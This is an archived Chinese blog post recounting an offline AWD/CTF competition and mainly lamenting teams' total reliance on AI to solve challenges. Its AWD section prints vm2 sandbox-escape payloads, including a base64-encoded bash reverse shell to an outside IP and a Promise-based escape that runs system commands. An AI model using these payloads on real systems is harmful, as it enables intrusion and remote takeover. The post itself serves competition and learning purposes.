---
title: 记某次线下AWD比赛 | Blog of AyaN0
author: AyaN0
blog_name: Blog of AyaN0
blog_url: https://ayan0.top/
source_url: https://ayan0.top/blog/%E8%AE%B0%E6%9F%90%E6%AC%A1%E7%BA%BF%E4%B8%8Bawd%E6%AF%94%E8%B5%9B
published_at: '2026-11-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 首先看我的发布时间，接着搜索一下这段时间有哪些国家级的AWD赛事，我相信你可以找到是什么比赛的 真是一场酣畅淋漓的赤石啊 比赛分为三个阶段 知识赛答题、关卡赛答题(也就是正常的CTF题目)，对抗题(AWD) 就按时间线来记吧
license: 版权归原作者所有
content_hash: sha256:6676acc398a56bd3b9b22be79c5aa07188adf71998e574145b916c0d9c8d8896
---

> **原文标题**：记某次线下AWD比赛 | Blog of AyaN0
> **作者 / 博客**：AyaN0（[Blog of AyaN0](https://ayan0.top/)）
> **原文链接**：<https://ayan0.top/blog/%E8%AE%B0%E6%9F%90%E6%AC%A1%E7%BA%BF%E4%B8%8Bawd%E6%AF%94%E8%B5%9B>
> **发布日期**：2026-11-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 记某次线下AWD比赛

~~首先看我的发布时间，接着搜索一下这段时间有哪些国家级的AWD赛事，我相信你可以找到是什么比赛的~~

真是一场酣畅淋漓的赤石啊

比赛分为三个阶段

知识赛答题、关卡赛答题(也就是正常的CTF题目)，对抗题(AWD)

就按时间线来记吧

> 后面的内容可能包含大量的情绪输出，非理性、客观的时间陈述，请理性看待

## 理论赛

也勾比赛，开局先延迟30分钟，一直没有消息，也没有事先通知，问工作人员就说还在问

![image-20261130000540996](./images/01.webp)

然后当答题开始的时候，有的人上不去平台，问工作人员一问，结果过了一会儿工作人员告诉他们**你们好像违规被封禁了**，于是哥们就开始了疯狂输出模式，感觉好像都要红温了

值得注意的是，有的人的电脑也开始红温了(指整个教室中巨大的电脑风扇转动声，到底是在跑什么呢，好难猜啊)

## CTF

依旧神秘题目，基本都是RE，MOBILE,MISC

misc还都是AI出的大便(感觉其实都是AI出的)，闹麻了

RE和MOBILE听队友说很大便，不太好逆，MISC稍微看了眼，是神秘流量+db+不知名文件+一个耄耋的gif(?)

还有一题是21个txt都有零宽字符隐写，但是这个隐写里面还搞了什么循环移位

总之不是大部分人类可以做出来的就是了。

在赛场你可以听到大量的风扇转动声~~线上可以AI一把梭你以为线下就不行了吗~~

如果前面还有收敛一点，这个时候基本是演都不演了，全是疯狂的push AI开始梭题目

坐我们前面的队伍token吞吐比队友快了十几倍至少有

> 什么叫我队友才出来三个字，你那边出来三四行了

感觉就是拼财力和设备，基本0人工参与，没意思。

额，原来还有更司马的

![image-20261129115913260](./images/02.webp)

也是不提早发通知，时间快到了就告诉你“**你好，没有顺延，我们直接开始**”

这个时候其实就已经有点不是很想打了...感觉真没意思，想签请假单直接出去了

## AWD

提交flag方式

```
./getflag
./hereiam -t 队伍签名
```

手上会有两个私地

端口扫了一下

第一个是web靶机，端口是3000，第二个pwn，端口10001

**当我看到端口是3000时其实已经感觉到事情不太对了**

上来就是黑盒sandbox

![image-20261129223005598](./images/03.webp)

那说啥了你冯没了，也不知道是自实现还是用的vm/vm2，并且也没给出版本

我们先假设是vm2,用了之前存的一些poc发现还有waf

![image-20261129121552492](./images/04.webp)

选择了流量最高的出法吗你这家伙。。

```
"process.main"+"Module.req"+"uire('chil"+"d_process').exec"+"Sync('ls')"
```

这个是可以绕的，但是问题就在于要怎么用这样的字符串去执行

接着试试了其他方法

```
global.process.mainModule.require('child_process').exec('echo
YmFzaCAtYyAiYmFzaCAtaSA%2BJiAvZGV2L3RjcC80Ny4xMjAuMC4yNDUvMzIzMiAwPiYxIg%3D%3D|ba
se64 -d|bash');
```

```
const { execFile } = require('child_process');
execFile('/bin/ls', ['-l'], (error, stdout, stderr) => {
       if (error) {
         console.error(`执行错误: ${error}`);
         return;
       }
       console.log(`命令输出: ${stdout}`);
     });
```

似乎都不行，偶然听后面的人说的是拼接，也不知道怎么拼接的。AI小子闹麻了

接着试了一下这个

```
eval(Buffer.from("YXN5bmMgZnVuY3Rpb24gZm4oKSB7DQogICAgKGZ1bmN0aW9uIHN0YWNrKCkgew0KICAgICAgICBuZXcgRXJyb3IoKS5zdGFjazsNCiAgICAgICAgc3RhY2soKTsNCiAgICB9KSgpOw0KfQ0KcCA9IGZuKCk7DQpwLmNvbnN0cnVjdG9yID0gew0KICAgIFtTeW1ib2wuc3BlY2llc106IGNsYXNzIEZha2VQcm9taXNlIHsNCiAgICAgICAgY29uc3RydWN0b3IoZXhlY3V0b3IpIHsNCiAgICAgICAgICAgIGV4ZWN1dG9yKA0KICAgICAgICAgICAgICAgICh4KSA9PiB4LA0KICAgICAgICAgICAgICAgIChlcnIpID0+IHsgcmV0dXJuIGVyci5jb25zdHJ1Y3Rvci5jb25zdHJ1Y3RvcigncmV0dXJuIHByb2Nlc3MnKSgpLm1haW5Nb2R1bGUucmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWNTeW5jKCd3aG9hbWknKS50b1N0cmluZzsgfQ0KICAgICAgICAgICAgKQ0KICAgICAgICB9DQogICAgfQ0KfTsNCnAudGhlbigpOw==",'base64').toString('ascii'));
```

然后就服务被打掉了，笑了。(这个是伏笔，**后面要考**)

![image-20261130000734071](./images/05.webp)

最后通过尝试

好像只能回显出这个

![image-20261129152500778](./images/06.webp)

或者是回显出Function什么来着，不知道为什么。

到这个时候，我已经开始质疑自己的想法了，难道说是AI参照vm写的自实现的沙箱吗

赛后问了打出来的小登，好像确实是vm2,并且是无回显，执行curl会执行一段时间(发生了堵塞)，超时了之后才会抛出报错

但是由于这里报错都是同一个报错，我也不敢确认是不是真的执行了~~这里脑抽了忘记通过sleep去确认~~

同时因为他们好像先拿下了pwn的机子，直接反弹shell，还是比较好确认是否执行成功

但是巧就巧在，这样神秘的题目，并且是可能需要历史CVE的exp的题目

有的队伍第一轮就拿到了机子，然后美美吃满，先承认也许别人确实厉害(不管是自己写的还是AI摸出来的

但是后面听说还有js的内存马在里面(我:?)

还是两三套，太难绷了，暂时想不到是自己现搓的，并且就算在CTF里面，需要注入JS的内存马场景也很少

那么感觉答案就很明显了啊，而且还能搓出这个，也可以想象到算力有多么恐怖了

在比赛快接近结束的时候，还有工作人员来询问某些队伍是否愿意在明天的颁奖上做发言分享经验

我想，经验也许是有的，**就是可能要些高配的电脑**，**一些企业/企业用二开的Agent**，**还要丢弃一点自己探索摸到入口的乐趣**，**最后再适当抛弃一些自己对题目的想法**(当然这里不是针对所有优胜者)

我没要求你比赛全程不用AI。我不是恶魔。

可是，线下赛全程全用AI 0人工是什么意思？你的比赛观念怎么了？你才打一两年CTF吧？再这样下去，你大三完全用AI跑两次CISCN，大四完全用AI跑四次CISCN，最后就变成赛博精神病了。

作为暴恐机动队，我得打败你了，真的

唉，和国防科大难兄难弟这块(比赛前还社工了一下发现他们队有个上半年同一个的老登，现在大四了，当时还有点不安desu)，上半年你还在我前面吃20w呢，怎么变这样了。这样真不敢想国赛会变成什么样的情况了，上半年还是需要热点乱飞才能做到，现在不连热点都一样用

![image-20261129235709971](./images/07.webp)

末法时代，**空悲切**
